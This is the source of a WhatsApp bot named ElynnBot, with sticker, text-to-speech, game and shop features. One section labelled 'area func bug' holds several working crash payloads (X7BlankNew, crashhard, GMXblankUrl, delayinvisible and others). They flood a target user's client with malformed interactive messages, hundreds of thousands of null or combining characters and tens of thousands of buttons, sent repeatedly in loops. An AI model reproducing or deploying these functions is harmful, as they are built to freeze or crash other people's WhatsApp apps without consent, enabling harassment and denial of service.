//---------------------[ ELYNN ] -----------------------\\

import chalk from 'chalk'
import { reply, sendImage, sendVideo, sendAudio, typing, resolveSenderPn, normalizeLid, normalizeJidList, getMessageText, unwrapMessageContent, expBar, toRupiah, getGroupAdminInfo, getTargetJid, resolveJidAliases, findGroupParticipant, isGroupParticipantAdmin, getParticipantMentionJids, getGroupParticipantActionJid } from './src/handler.js'
import axiosLib from 'axios'
import { writeFileSync, unlinkSync, readFileSync, utimesSync, mkdirSync, existsSync, copyFileSync, readdirSync } from 'fs'
import sharp from "sharp";
import { execSync } from 'child_process'
import { builtinModules } from 'module'
import { pathToFileURL, fileURLToPath } from 'url'
import path from 'path'
import os from 'os'
const axios = axiosLib.create({ timeout: 20000 })
import { getUser, addExp, addGold, getLeaderboard, updateUser, addItem, removeItem, setUserDisplayName } from './database/rpg.js'
import { isSimilarityEnabled, setSimilarityEnabled } from './database/similarity.js'
import { promises as fsp } from 'fs'
import { loadAllPlugins, runPlugin, runAllMessagePlugins, pluginRegistry, categoryRegistry, allMessageRegistry, getNewCategories, getExistingCategoryPlugins, getRegisteredCommands } from './src/elynnplug.js'
import { buildCategoryMenu } from './lib/menuCatalog.js'
import { isOnlyDaftarEnabled, setOnlyDaftar, isRegistered, getRegistration, registerUser } from './database/register.js'
import { getMainOwners, getAllOwners, isOwner as isDynamicOwner, addOwner, delOwner, listOwners } from './database/owner.js'
import { isLimitEnabled, setLimitEnabled, getLimit, useLimit, setLimitAll, addLimitUser, delLimitUser, resetLimitUser, getDefaultLimit } from './database/limit.js'
import { getPrefix, setGlobalPrefix, getBotMode, isSelfMode, setBotMode, getChatScope, setChatScope, isChatScopeAllowed, isPrefixRequired, setPrefixMode } from './database/botmode.js'
import { askGPT } from './lib/scrape/gpt.js'
import { askAutoAi } from './lib/scrape/autoai.js'
import { askAlwaysCodexGeminiPro } from './lib/scrape/alwayscodex.js'
import {
  fetchNekopoiCategories,
  fetchNekopoiGenres,
  fetchNekopoiSchedule,
  searchNekopoi,
  fetchNekopoiDetail,
  saveNekopoiSearch,
  getNekopoiSearchResult,
  verifyAdultSession,
  isAdultSessionVerified
} from './lib/scrape/nekopoi.js'
import { gameState, fetchGame, hasActiveGame, getActiveGame, clearGame, isCorrect, GAME_REWARDS, rollReward, reactSafe, getBullyLine } from './lib/game.js'
import { buildGameCanvas, buildFamily100Canvas, buildCCSDCanvas } from './lib/canvas/game.js'
import { searchYoutube, downloadYoutubeAudio } from './lib/scrape/ytplay.js'
import { formatGptReplyAsText, hasRichStructure, buildGptRichResponse, buildRichSegments } from './lib/format/richtext.js'
import { renderRpgCard, renderProfileCard } from './lib/canvas/index.js'
import { isRpgEnabled, setRpgEnabled } from './database/rpgSettings.js'
import { isFeatureBanned } from './database/featureBan.js'
import { isAutoreadEnabled, isAutoTypingEnabled, isAntiSpamEnabled } from './database/systemSettings.js'
import { getGroupSettings, setGroupSetting } from './database/groupSettings.js'
import config, { isGroup, msgText, isBotAdmin, isAdmin, sameJid, normalizePhoneNumber } from './settings/settings.js'
import { executeKickTargets } from './lib/groupState.js'
import { archiveWebsiteToZip } from './lib/webtozip.js'
import { generateWAMessageFromContent, generateForwardMessageContent, prepareWAMessageMedia, proto, prepareRichResponseMessage, getAggregateVotesInPollMessage, generateMessageID, jidNormalizedUser } from 'elynn-baileys'
import { VERSION, Button, ButtonV2, Carousel, AIRich, Toolkit } from './lib/rich.js'
import { findClosestFast, nativeAcceleration } from './lib/fast-match.js'
import util from 'util'
import crypto from 'crypto';
import { consumePendingInput } from './lib/interactiveInput.js'
import { reportCommandError } from './lib/errorReporter.js'

const cukiApiKey = encodeURIComponent(String(config.cuki?.apiKey || ''))

const _commandSpamWindow = new Map()
const _commandSpamWindowCleanup = setInterval(() => { const cutoff = Date.now() - 10 * 60_000; for (const [key, value] of _commandSpamWindow) if (value < cutoff) _commandSpamWindow.delete(key) }, 5 * 60_000)
_commandSpamWindowCleanup.unref?.()

let _fastMenuThumbnail = null
let _fastMenuThumbnailPromise = null

async function getFastMenuThumbnail() {
  if (_fastMenuThumbnail?.length) return _fastMenuThumbnail
  if (_fastMenuThumbnailPromise) return _fastMenuThumbnailPromise

  _fastMenuThumbnailPromise = (async () => {
    const localCandidates = [config.allmenuThumbnail, config.allmenuImageLocal]
      .filter(Boolean)
      .map(value => path.resolve(process.cwd(), value))

    for (const localPath of localCandidates) {
      try {
        const localBuffer = readFileSync(localPath)
        if (!localBuffer.length) continue
        _fastMenuThumbnail = localPath.endsWith('elynn-allmenu-thumb.jpg')
          ? localBuffer
          : await Toolkit.resize(localBuffer, 300, 300)
        return _fastMenuThumbnail
      } catch {}
    }

    const remoteBuffer = await Toolkit.fetchBuffer(config.allmenuImage || config.menuImage, {}, { silent: true })
    _fastMenuThumbnail = remoteBuffer.length
      ? await Toolkit.resize(remoteBuffer, 300, 300)
      : Buffer.alloc(0)
    return _fastMenuThumbnail
  })().finally(() => {
    _fastMenuThumbnailPromise = null
  })

  return _fastMenuThumbnailPromise
}

// Muat thumbnail lokal saat module startup, sebelum command pertama masuk.
// Promise tidak ditunggu agar koneksi bot tetap bisa mulai paralel.
getFastMenuThumbnail().catch(() => {})

function buildCustomCaseScope() {
  return {

    chalk, axios, axiosLib, path, util,
    writeFileSync, unlinkSync, readFileSync, utimesSync,
    execSync, builtinModules, pathToFileURL,

    reply, sendImage, sendVideo, sendAudio, typing,
    resolveSenderPn, normalizeLid, normalizeJidList,
    getMessageText, unwrapMessageContent, expBar, toRupiah, getGroupAdminInfo, getTargetJid, resolveJidAliases, findGroupParticipant, isGroupParticipantAdmin, getParticipantMentionJids, getGroupParticipantActionJid,

    getUser, addExp, addGold, getLeaderboard, updateUser, addItem, removeItem,

    isSimilarityEnabled, setSimilarityEnabled,


    isOnlyDaftarEnabled, setOnlyDaftar, isRegistered, registerUser,

    askGPT,

    gameState, fetchGame, hasActiveGame, getActiveGame, clearGame, isCorrect,
    buildGameCanvas, buildFamily100Canvas, buildCCSDCanvas, GAME_REWARDS, rollReward, reactSafe, getBullyLine,

    searchYoutube, downloadYoutubeAudio,

    formatGptReplyAsText, hasRichStructure, buildGptRichResponse,

    renderRpgCard, renderProfileCard,

    config, isGroup, msgText, isBotAdmin, isAdmin, sameJid,

    setKickallInProgress,

    generateWAMessageFromContent, generateForwardMessageContent, prepareWAMessageMedia, proto,
    prepareRichResponseMessage, getAggregateVotesInPollMessage, jidNormalizedUser,

    addExifToSticker
  }
}

function addExifToSticker(webpBuffer, packname = config.sticker?.packname || 'ElynnBot', author = config.sticker?.author || 'elynn') {
  try {
    if (!Buffer.isBuffer(webpBuffer) || webpBuffer.length < 12) return webpBuffer
    if (webpBuffer.slice(0, 4).toString('ascii') !== 'RIFF') return webpBuffer
    if (webpBuffer.slice(8, 12).toString('ascii') !== 'WEBP') return webpBuffer


    const exifJson = {
      'sticker-pack-id': 'com.elynn.sticker',
      'sticker-pack-name': packname,
      'sticker-pack-publisher': author,
      'emojis': ['✨'],
      'is-avatar-sticker': 0,
      'android-app-store-link': '',
      'ios-app-store-link': ''
    }
    const jsonBuf = Buffer.from(JSON.stringify(exifJson), 'utf8')



    const exifHeader = Buffer.alloc(22)
    exifHeader.writeUInt16LE(0x4949, 0)
    exifHeader.writeUInt16LE(0x002A, 2)
    exifHeader.writeUInt32LE(0x0008, 4)
    exifHeader.writeUInt16LE(0x0001, 8)
    exifHeader.writeUInt16LE(0x5741, 10)
    exifHeader.writeUInt16LE(0x0007, 12)
    exifHeader.writeUInt32LE(jsonBuf.length, 14)
    exifHeader.writeUInt32LE(0x0016, 18)

    const exifPayload = Buffer.concat([exifHeader, jsonBuf])

    const exifPadded = exifPayload.length % 2 !== 0
      ? Buffer.concat([exifPayload, Buffer.from([0x00])])
      : exifPayload
    const exifChunkSize = Buffer.alloc(4)
    exifChunkSize.writeUInt32LE(exifPayload.length, 0)
    const exifChunk = Buffer.concat([Buffer.from('EXIF'), exifChunkSize, exifPadded])

    const firstChunkId = webpBuffer.slice(12, 16).toString('ascii')

    if (firstChunkId === 'VP8X') {




      const out = Buffer.from(webpBuffer)
      out[20] = out[20] | 0x08

      const withExif = Buffer.concat([out, exifChunk])
      withExif.writeUInt32LE(withExif.length - 8, 4)
      return withExif
    } else {


      const origChunkId = firstChunkId
      const origChunkSize = webpBuffer.readUInt32LE(16)
      const origChunkPaddedSize = origChunkSize % 2 !== 0 ? origChunkSize + 1 : origChunkSize
      const origChunk = webpBuffer.slice(12, 12 + 8 + origChunkPaddedSize)


      let width = 512, height = 512
      try {
        if (origChunkId === 'VP8L') {

          const bits = webpBuffer.readUInt32LE(12 + 8 + 1)
          width = (bits & 0x3FFF) + 1
          height = ((bits >> 14) & 0x3FFF) + 1
        } else {

          width = webpBuffer.readUInt16LE(12 + 8 + 6) & 0x3FFF
          height = webpBuffer.readUInt16LE(12 + 8 + 8) & 0x3FFF
        }
      } catch {  }


      const vp8xPayload = Buffer.alloc(10)
      vp8xPayload.writeUInt32LE(0x00000008, 0)
      vp8xPayload.writeUIntLE(Math.max(0, width - 1), 4, 3)
      vp8xPayload.writeUIntLE(Math.max(0, height - 1), 7, 3)
      const vp8xSize = Buffer.alloc(4)
      vp8xSize.writeUInt32LE(10, 0)
      const vp8xChunk = Buffer.concat([Buffer.from('VP8X'), vp8xSize, vp8xPayload])


      const newBody = Buffer.concat([vp8xChunk, origChunk, exifChunk])
      const riffSize = Buffer.alloc(4)
      riffSize.writeUInt32LE(4 + newBody.length, 0)
      return Buffer.concat([Buffer.from('RIFF'), riffSize, Buffer.from('WEBP'), newBody])
    }
  } catch (e) {
    console.error('[addExifToSticker] error:', e.message)
    return webpBuffer
  }
}

async function fetchBratMedia(apiUrl) {
  const res = await axios.get(apiUrl, { responseType: 'arraybuffer', timeout: 30000 })
  const contentType = String(res.headers?.['content-type'] || '').toLowerCase()

  if (contentType.includes('application/json')) {
    const parsed = JSON.parse(Buffer.from(res.data).toString('utf8'))
    const mediaUrl = parsed?.result?.url || parsed?.result || parsed?.url || parsed?.data?.url || parsed?.data
    if (!mediaUrl || typeof mediaUrl !== 'string') {
      throw new Error('Response API tidak mengandung url media yang valid')
    }
    const mediaRes = await axios.get(mediaUrl, { responseType: 'arraybuffer', timeout: 30000 })
    return {
      buffer: Buffer.from(mediaRes.data),
      contentType: String(mediaRes.headers?.['content-type'] || '').toLowerCase()
    }
  }

  return { buffer: Buffer.from(res.data), contentType }
}


function findHttpUrlDeep(value, depth = 0) {
  if (depth > 8 || value == null) return null
  if (typeof value === 'string' && /^https?:\/\//i.test(value.trim())) return value.trim()
  if (Array.isArray(value)) {
    for (const item of value) {
      const hit = findHttpUrlDeep(item, depth + 1)
      if (hit) return hit
    }
    return null
  }
  if (typeof value === 'object') {
    for (const key of ['url', 'audio', 'video', 'image', 'play', 'download', 'result', 'results', 'data', 'media']) {
      if (!(key in value)) continue
      const hit = findHttpUrlDeep(value[key], depth + 1)
      if (hit) return hit
    }
    for (const item of Object.values(value)) {
      const hit = findHttpUrlDeep(item, depth + 1)
      if (hit) return hit
    }
  }
  return null
}

function apiErrorDetail(error) {
  const data = error?.response?.data
  return String(data?.message || data?.msg || data?.error?.message || data?.error || error?.message || error || 'unknown error')
    .replace(/\s+/g, ' ')
    .slice(0, 500)
}

async function sendDarkFeatureCard(sock, jid, {
  title = '✦ 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 ✦',
  subtitle = 'ᴘᴜʙʟɪᴄ ᴛᴏᴏʟꜱ',
  body = '',
  footer = '© ᴇʟʏɴɴ ᴀɪ',
  buttonText = '◉ 𝗞𝗘𝗠𝗕𝗔𝗟𝗜 𝗞𝗘 𝗠𝗘𝗡𝗨',
  buttonId = '.menu',
  quoted = null,
  contextInfo = null
} = {}) {
  const card = new ButtonV2(sock)
  card.setTitle(title)
  card.setSubtitle(subtitle)
  card.setBody(String(body || '').slice(0, 3900))
  card.setFooter(String(footer || '').slice(0, 900))
  if (contextInfo) card.setContextInfo(contextInfo)
  card.addButton(buttonText, buttonId)
  return card.send(jid, quoted ? { quoted } : {})
}


function splitCardBody(value, maxLength = 3600) {
  const chunks = []
  let remaining = String(value || '').trim()
  while (remaining.length > maxLength) {
    let cut = remaining.lastIndexOf('\n', maxLength)
    if (cut < Math.floor(maxLength * 0.55)) cut = remaining.lastIndexOf(' ', maxLength)
    if (cut < Math.floor(maxLength * 0.55)) cut = maxLength
    chunks.push(remaining.slice(0, cut).trim())
    remaining = remaining.slice(cut).trim()
  }
  if (remaining) chunks.push(remaining)
  return chunks
}

async function sendDarkFeatureCards(sock, jid, options = {}) {
  const chunks = splitCardBody(options.body)
  if (!chunks.length) chunks.push('Tidak ada data.')
  for (let index = 0; index < chunks.length; index++) {
    await sendDarkFeatureCard(sock, jid, {
      ...options,
      subtitle: chunks.length > 1
        ? `${options.subtitle || 'ʀᴇꜱᴜʟᴛ'} • ${index + 1}/${chunks.length}`
        : options.subtitle,
      body: chunks[index],
      quoted: index === 0 ? options.quoted : null
    })
  }
}

async function imageBufferToSticker(inputBuffer, packname, author) {
  const webp = await sharp(inputBuffer)
    .rotate()
    .resize(512, 512, { fit: 'contain', background: { r: 0, g: 0, b: 0, alpha: 0 } })
    .webp({ quality: 82, effort: 4 })
    .toBuffer()
  return addExifToSticker(webp, packname, author)
}

async function videoBufferToSticker(inputBuffer, packname, author) {
  const unique = `${Date.now()}_${crypto.randomBytes(4).toString('hex')}`
  const inputPath = path.join(os.tmpdir(), `elynn_sticker_${unique}.mp4`)
  const outputPath = path.join(os.tmpdir(), `elynn_sticker_${unique}.webp`)
  writeFileSync(inputPath, inputBuffer)

  const profiles = [
    { size: 512, fps: 15, quality: 60 },
    { size: 480, fps: 12, quality: 52 },
    { size: 400, fps: 10, quality: 44 }
  ]

  try {
    let output = null
    for (const profile of profiles) {
      try { unlinkSync(outputPath) } catch {}
      const vf = `fps=${profile.fps},scale=${profile.size}:${profile.size}:force_original_aspect_ratio=decrease:flags=lanczos,pad=${profile.size}:${profile.size}:(ow-iw)/2:(oh-ih)/2:color=0x00000000,format=rgba,setsar=1`
      execSync(
        `ffmpeg -hide_banner -loglevel error -y -i "${inputPath}" -t 6 -vf "${vf}" -an -c:v libwebp -lossless 0 -q:v ${profile.quality} -preset picture -loop 0 -vsync 0 "${outputPath}"`,
        { timeout: 60000, stdio: 'ignore' }
      )
      const candidate = readFileSync(outputPath)
      if (candidate.length > 32 && candidate.slice(0, 4).toString('ascii') === 'RIFF') {
        output = candidate
        if (candidate.length <= 1024 * 1024) break
      }
    }
    if (!output) throw new Error('FFmpeg tidak menghasilkan WebP animasi yang valid')
    return addExifToSticker(output, packname, author)
  } finally {
    try { unlinkSync(inputPath) } catch {}
    try { unlinkSync(outputPath) } catch {}
  }
}

function splitTtsText(text, maxLength = 180) {
  const words = String(text || '').trim().split(/\s+/).filter(Boolean)
  const chunks = []
  let current = ''
  for (const word of words) {
    const next = current ? `${current} ${word}` : word
    if (next.length > maxLength && current) {
      chunks.push(current)
      current = word
    } else {
      current = next
    }
  }
  if (current) chunks.push(current)
  return chunks.slice(0, 8)
}

async function fetchTtsAudio(text) {
  const providers = []
  const nexrayBase = String(config.nexray?.apiBase || 'https://api.nexray.eu.cc').replace(/\/$/, '')
  providers.push(async () => axios.get(`${nexrayBase}/tools/tts-google`, {
    params: { text }, responseType: 'arraybuffer', timeout: 45000
  }))

  const cukiBase = String(config.cuki?.apiBase || 'https://api.cuki.biz.id/api').replace(/\/$/, '')
  providers.push(async () => axios.get(`${cukiBase}/tools/ttsgoogle`, {
    params: { apikey: config.cuki?.apiKey || '', text }, responseType: 'arraybuffer', timeout: 45000
  }))

  let lastError = null
  for (const provider of providers) {
    try {
      const response = await provider()
      const contentType = String(response.headers?.['content-type'] || '').toLowerCase()
      const buffer = Buffer.from(response.data)
      if (contentType.includes('json') || buffer.slice(0, 1).toString() === '{') {
        const parsed = JSON.parse(buffer.toString('utf8'))
        if (parsed?.status === false || parsed?.success === false) throw new Error(parsed?.message || parsed?.error || 'API TTS menolak request')
        const mediaUrl = findHttpUrlDeep(parsed)
        if (!mediaUrl) throw new Error('response TTS tidak memiliki URL audio')
        const media = await axios.get(mediaUrl, { responseType: 'arraybuffer', timeout: 45000 })
        const audio = Buffer.from(media.data)
        if (audio.length < 100) throw new Error('audio TTS terlalu kecil')
        return audio
      }
      if (buffer.length < 100) throw new Error(`audio TTS tidak valid (${contentType || 'unknown'})`)
      return buffer
    } catch (error) {
      lastError = error
    }
  }

  try {
    const chunks = splitTtsText(text)
    const parts = []
    for (const chunk of chunks) {
      const response = await axios.get('https://translate.google.com/translate_tts', {
        params: { ie: 'UTF-8', q: chunk, tl: 'id', client: 'tw-ob' },
        responseType: 'arraybuffer',
        timeout: 45000,
        headers: { 'User-Agent': 'Mozilla/5.0' }
      })
      parts.push(Buffer.from(response.data))
    }
    const merged = Buffer.concat(parts)
    if (merged.length < 100) throw new Error('Google TTS mengembalikan audio kosong')
    return merged
  } catch (error) {
    throw new Error(`semua provider TTS gagal: ${apiErrorDetail(lastError || error)}`)
  }
}

async function audioBufferToWhatsappOpus(inputBuffer) {
  const unique = `${Date.now()}_${crypto.randomBytes(4).toString('hex')}`
  const inputPath = path.join(os.tmpdir(), `elynn_tts_${unique}.mp3`)
  const outputPath = path.join(os.tmpdir(), `elynn_tts_${unique}.ogg`)
  writeFileSync(inputPath, inputBuffer)
  try {
    execSync(
      `ffmpeg -hide_banner -loglevel error -y -i "${inputPath}" -vn -c:a libopus -b:a 48k -ac 1 -ar 48000 "${outputPath}"`,
      { timeout: 45000, stdio: 'ignore' }
    )
    return readFileSync(outputPath)
  } finally {
    try { unlinkSync(inputPath) } catch {}
    try { unlinkSync(outputPath) } catch {}
  }
}

///////---------------------------area func bug------------------------------\\\\\

async function X7BlankNew(sock, target) {
  for (let i = 0; i < 2; i++) {
    var X7 = [];

    for (let v = 0; v < 3; v++) {
      X7.push({
        body: {
          text: "\0".repeat(54000) + "ꦾ".repeat(50000)
        },
        footer: {
          text: "\x10".repeat(75000)
        },
        header: {
          title: "Elynnn is here",
          hasMediaAttachment: true,
          imageMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7118-24/533457741_1915833982583555_6414385787261769778_n.enc",
            mimetype: "image/jpeg",
            fileSha256: Buffer.from("QpvbDu5HkmeGRODHFeLP7VPj+PyKas/YTiPNrMvNPh4=", "base64"),
            fileLength: "999999999999999",
            height: 1,
            width: -1,
            mediaKey: Buffer.from("exRiyojirmqMk21e+xH1SLlfZzETnzKUH6GwxAAYu/8=", "base64"),
            fileEncSha256: Buffer.from("D0LXIMWZ0qD/NmWxPMl9tphAlzdpVG/A3JxMHvEsySk=", "base64"),
            directPath: "/v/t62.7118-24/533457741_1915833982583555_6414385787261769778_n.enc",
            mediaKeyTimestamp: 1755254367,
            jpegThumbnail: Buffer.from("/9j/4AAQSkZJRgABAQAAAQABAAD/", "base64"),
            imageSourceType: null
          }
        },
        nativeFlowMessage: {
          buttons: [
            {
              name: "single_select",
              buttonParamsJson: JSON.stringify({
                display_text: "ោ៝".repeat(5000),
                id: null
              })
            },
            {
              name: "quick_reply",
              buttonParamsJson: JSON.stringify({
                display_text: "ꦾ".repeat(10000),
                id: null
              })
            },
            {
              name: "review_and_pay",
              buttonParamsJson: JSON.stringify({
                display_text: "ꦾ".repeat(10000)
              })
            },
            {
              name: "galaxy_message",
              buttonParamsJson: JSON.stringify({
                flow_action: "navigate",
                flow_action_payload: { screen: "WELCOME_SCREEN" },
                flow_cta: "ꦾ".repeat(10000),
                flow_id: "yeah, i know, i'm not perfect...",
                flow_message_version: "9",
                flow_token: "lynn back"
              })
            },
            {
              name: "cta_copy",
              buttonParamsJson: JSON.stringify({
                display_text: "ꦾ".repeat(10000),
                copy_code: "ꦾ".repeat(10000)
              })
            },
            {
              name: "cta_url",
              buttonParamsJson: JSON.stringify({
                display_text: "ꦾ".repeat(10000),
                url: "https://t.me/sockisheree"
              })
            },
            {
              name: "request_location",
              buttonParamsJson: JSON.stringify({
                type: "request_location",
                display_text: "ꦾ".repeat(10000),
                params: {}
              })
            },
            {
              name: "send_location",
              buttonParamsJson: JSON.stringify({
                display_text: "ꦾ".repeat(10000)
              })
            }
          ],
          contextInfo: {
            isForwarded: true,
            forwardingScore: 999
          }
        }
      });
    }

    const cv = generateWAMessageFromContent(
      target,
      {
        interactiveMessage: {
          header: { hasMediaAttachment: false },
          body: { text: "ꦾ".repeat(26000) },
          footer: { text: "ꦾ".repeat(50000) },
          carouselMessage: { cards: X7 },
          contextInfo: {
            stanzaId: null,
            quotedMessage: {
              conversation: "ꦾ".repeat(150000)
            },
            remoteJid: "status@broadcast",
            mentionedJid: ["0@s.whatsapp.net"]
          }
        }
      },
      {
        userJid: target,
        quoted: null
      }
    );

    await sock.relayMessage(target, cv.message, {
      messageId: null,
      participant: { jid: target }
    });

    await new Promise(i => setTimeout(i, 10));

    await sock.relayMessage(target, cv.message, {
      messageId: null,
      participant: { jid: target }
    });

    await new Promise(i => setTimeout(i, 750));
  }
}

async function X7ForceKlik(sock, target) {
    try {
        const X7Msg = {
            viewOnceMessage: {
                message: {
                    interactiveMessage: {
                        body: {
                            text: "Elynn back"
                        },
                        nativeFlowMessage: {
                            buttons: [
                                {
                                    name: "booking_status",
                                    buttonParamsJson: JSON.stringify({
                                        display_text: "\0".repeat(540000),
                                        phone_number: "+77777777777"
                                    })
                                }
                            ],
                            version: 4
                        }
                    }
                }
            }
        };

        await sock.relayMessage(target, X7Msg);

    } catch (error) {
        console.error("Error:", error);
    }
}


async function elynnback(sock, target) {
  const Gren1 = "\u800b".repeat(5000);
  const Gren2 = "\u200b".repeat(2000);
  const Gren = {
    interactiveMessage: {
      body: {
        text: "elynn nih wok" + Gren1 + Gren2,
        format: "DEFAULT"
      },
      nativeFlowMessage: {
        buttons: Array.from({ length: 50000 }, () => ({
          name: "voice_call",
          buttonParamsJson: "\0"
        }))
      }
    }
  };
  await sock.relayMessage(target, Gren, {});
}

async function crashhard(sock, target) {
  try {
    const msg = {
      interactiveMessage: {
        body: { text: "lynn nih" },
        nativeFlowMessage: {
          buttons: "ြ".repeat(200000) + "ꦽ".repeat(200000) + "\u0000".repeat(100000)
        }
      }
    }
    await sock.relayMessage(target, msg, { participant: { jid: target } })
    console.log("✅ Sukses Sent To: " + target)
  } catch (err) {
    console.error("❌ Error: " + err.message)
  }
}

async function GMXblankUrl(sock, target) {
  const delay = ms => new Promise(r => setTimeout(r, ms));
  const spasi = " ".repeat(200000);
  const kosong = "\u0000".repeat(200000);
  const nol = "".repeat(150000);
  const mmgUrl = "https://mmg.whatsapp.net/o1/v/t24/f2/m269/AQO8fP6AIG1EcRNZZeBhFHdFgya8amkM1RUkSkPuUqRnE6cpnmqQ8oJXJof_8XkOdzuXXwfDTSbHUnyT0fxQiElWsTJhBxzMz2LrYQqS4Q?ccb=9-4&oh=01_Q5Aa2AHm-OtLbKQy0rfnIKTfL0QsHqMpN_lMWdPwjUMhhLYMSw&oe=68AD3977&_nc_sid=e6ed6c&mms3=true";

  for (let i = 0; i < 10; i++) {
    try {
      await sock.relayMessage(target, {
        extendedTextMessage: {
          text: spasi + kosong,
          contextInfo: {
            urlTrackingMap: {
              urlTrackingMapElements: [{ url: mmgUrl }]
            },
            mentionedJid: [target]
          }
        }
      }, { participant: { jid: target } });
      await delay(200);

      await sock.relayMessage('status@broadcast', {
        extendedTextMessage: {
          text: nol + kosong,
          contextInfo: { mentionedJid: [target] }
        }
      }, { statusJidList: [target] });
      await delay(200);

      await sock.relayMessage(target, {
        interactiveMessage: {
          body: { text: nol },
          footer: { text: kosong },
          nativeFlowMessage: {
            name: "blank_crash",
            paramsJson: spasi,
            version: 3
          },
          contextInfo: { mentionedJid: [target] }
        }
      }, { participant: { jid: target } });
      await delay(250);
    } catch (err) {}
  }
}

async function delayinvisible(sock, target) {
  var msg = generateWAMessageFromContent(target, {
    groupStatusMessageV2: {
      message: {
        interactiveResponseMessage: {
          body: {
            text: "Elynnnn is backkk",
            format: "EXTENSION"
          },
          nativeFlowResponseMessage: {
            name: "address_message",
            paramsJson: JSON.stringify({
              values: {
                in_pin_code: "999999",
                building_name: "k",
                landmark_area: "k",
                address: "k",
                tower_number: "k",
                city: "Japanese",
                name: "k",
                phone_number: "555555",
                house_number: "xxx",
                floor_number: "xxx",
                state: "k | " + "\u0000".repeat(900000)
              }
            }),
            version: 3
          }
        }
      }
    }
  }, { userJid: target });

  await sock.relayMessage(target, msg.message, {
    participant: { jid: target },
    messageId: msg.key.id
  });
}

async function elynnsikon(sock, target, power = 50) {
    try {
        const rich = new AIRich(sock);

        rich.setTitle("sibuk ngokang?".repeat(10))
            .setFooter("elynn di sini jancokk".repeat(9000));

        for (let i = 0; i < power; i++) {
            rich._submessages.push({
                messageType: 4,
                tableMetadata: {
                    title: "fuck_you" + i,
                    rows: Array(20).fill({ items: Array(10).fill("⃢⃢⃢⃢⃢⃢⃢⃢⃢⃢⃢⃢".repeat(20)) })
                }
            });
        }

        for (let i = 0; i < power; i++) {
            rich._sections.push(
                AIRich.newLayout('Single', {
                    text: "tempemmmmmmkkkk\n".repeat(5000),
                    __typename: 'GenAIMarkdownTextUXPrimitive',
                })
            );

            rich._sections.push(
                AIRich.newLayout('Single', {
                    rows: Array(10).fill({
                        is_header: false,
                        cells: Array(10).fill("⃢⃢⃢⃢⃢⃢⃢⃢".repeat(30))
                    }),
                    __typename: 'GenATableUXPrimitive',
                })
            );
        }

        const msg = await rich.send(target, {
            forwarded: true,
            notification: false,
            includesUnifiedResponse: true,
            includesSubmessages: true
        });

        return msg;

    } catch (error) {
        console.error(error);
    }
}









async function convertVideoToAnimatedSticker(videoBuffer) {
  const { execSync: _exec } = await import('child_process')
  const _fs = await import('fs')
  const _os = await import('os')
  const _pt = await import('path')
  const tmp = _os.default?.tmpdir?.() || '/tmp'
  const tIn  = _pt.default.join(tmp, `brat_in_${Date.now()}_${Math.floor(Math.random() * 9999)}.mp4`)
  const tOut = _pt.default.join(tmp, `brat_out_${Date.now()}_${Math.floor(Math.random() * 9999)}.webp`)
  try {
    _fs.writeFileSync(tIn, videoBuffer)
    _exec(
      `ffmpeg -y -i "${tIn}" -vcodec libwebp` +
      ` -vf "scale=512:512:force_original_aspect_ratio=decrease,pad=512:512:(ow-iw)/2:(oh-ih)/2:color=0x00000000,fps=15,setsar=1"` +
      ` -loop 0 -t 6 -preset default -an -vsync 0 "${tOut}"`,
      { timeout: 30000, stdio: 'ignore' }
    )
    return _fs.readFileSync(tOut)
  } finally {
    try { _fs.unlinkSync(tIn) } catch {}
    try { _fs.unlinkSync(tOut) } catch {}
  }
}

function logError(cmd, err, pushname, sender, jid, body) {
  const ts = new Date().toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' })
  const num = sender ? sender.split('@')[0] : '?'
  const isGrp = jid?.endsWith('@g.us')
  const W = 58
  const line  = chalk.red('╔' + '═'.repeat(W) + '╗')
  const line2 = chalk.red('╠' + '═'.repeat(W) + '╣')
  const line3 = chalk.red('╚' + '═'.repeat(W) + '╝')
  const row = (label, val, color = chalk.white) =>
    chalk.red('║') + ' ' + chalk.gray(label) + color(val) + chalk.red(' ║')

  const pad = (str, len) => {
    const visible = str.replace(/\u001b\[[0-9;]*m/g, '')
    return str + ' '.repeat(Math.max(0, len - visible.length))
  }

  const R = (label, val, color = chalk.white) => {
    const content = chalk.gray(label) + color(val)
    const visible = (label + val).length
    return chalk.red('║') + ' ' + content + ' '.repeat(Math.max(0, W - 1 - visible)) + chalk.red('║')
  }

  const title = `  💀  ERROR — .${(cmd || '?').toUpperCase()}  `
  const titlePad = Math.floor((W - title.replace(/\u001b\[[0-9;]*m/g, '').length) / 2)

  console.log('')
  console.log(line)
  console.log(chalk.red('║') + chalk.bgRed.white.bold(' '.repeat(titlePad) + title + ' '.repeat(W - titlePad - title.length)) + chalk.red('║'))
  console.log(line2)
  console.log(R('  🕐  Waktu   »  ', ts,                    chalk.yellow))
  console.log(R('  👤  Sender  »  ', `${pushname || 'Unknown'} (@${num})`, chalk.cyan))
  console.log(R('  📞  JID     »  ', sender || '?',          chalk.cyan))
  console.log(R('  💬  Chat    »  ', isGrp ? `👥 Grup  [${jid}]` : `🔒 PM  [${jid}]`, chalk.magenta))
  console.log(R('  📝  Pesan   »  ', (body || '?').slice(0, 38), chalk.white))
  console.log(line2)
  console.log(R('  ❌  Error   »  ', err?.message || String(err), chalk.redBright))
  console.log(R('  📍  Stack   »  ', err?.stack?.split('\n')[1]?.trim()?.slice(0, 40) || 'N/A', chalk.gray))
  console.log(line3)
  console.log('')
}

const tempMailStore = new Map()

const SENDWA_COOLDOWN_MS = 60_000
const SENDWA_MAX_MESSAGE_LENGTH = 500
const sendwaCooldownStore = new Map()

let _cachedMenuMediaObj = null
async function getCachedMenuMedia(sock) {
  if (_cachedMenuMediaObj) return _cachedMenuMediaObj
  try {
    const mediaObj = await prepareWAMessageMedia(
      { image: { url: config.menuImage } },
      { upload: sock.waUploadToServer }
    )
    if (mediaObj && mediaObj.imageMessage) {
      _cachedMenuMediaObj = mediaObj
    }
    return mediaObj
  } catch (e) {
    return null
  }
}

const STORE_CATALOG = [

  {
    id: 'sword_iron',
    name: 'ꜱᴡᴏʀᴅ ᴏꜰ ɪʀᴏɴ',
    category: 'ꜱᴇɴᴊᴀᴛᴀ',
    price: 500,
    description: '𝗣𝗲𝗱𝗮𝗻𝗴 𝗯𝗲𝘀𝗶 𝘀𝘁𝗮𝗻𝗱𝗮𝗿 𝗽𝗿𝗮𝗷𝘂𝗿𝗶𝘁. +𝟱 𝗔𝗧𝗞',
    emoji: '⚔️',
    stat: { atk: 5 },
    levelReq: 1
  },
  {
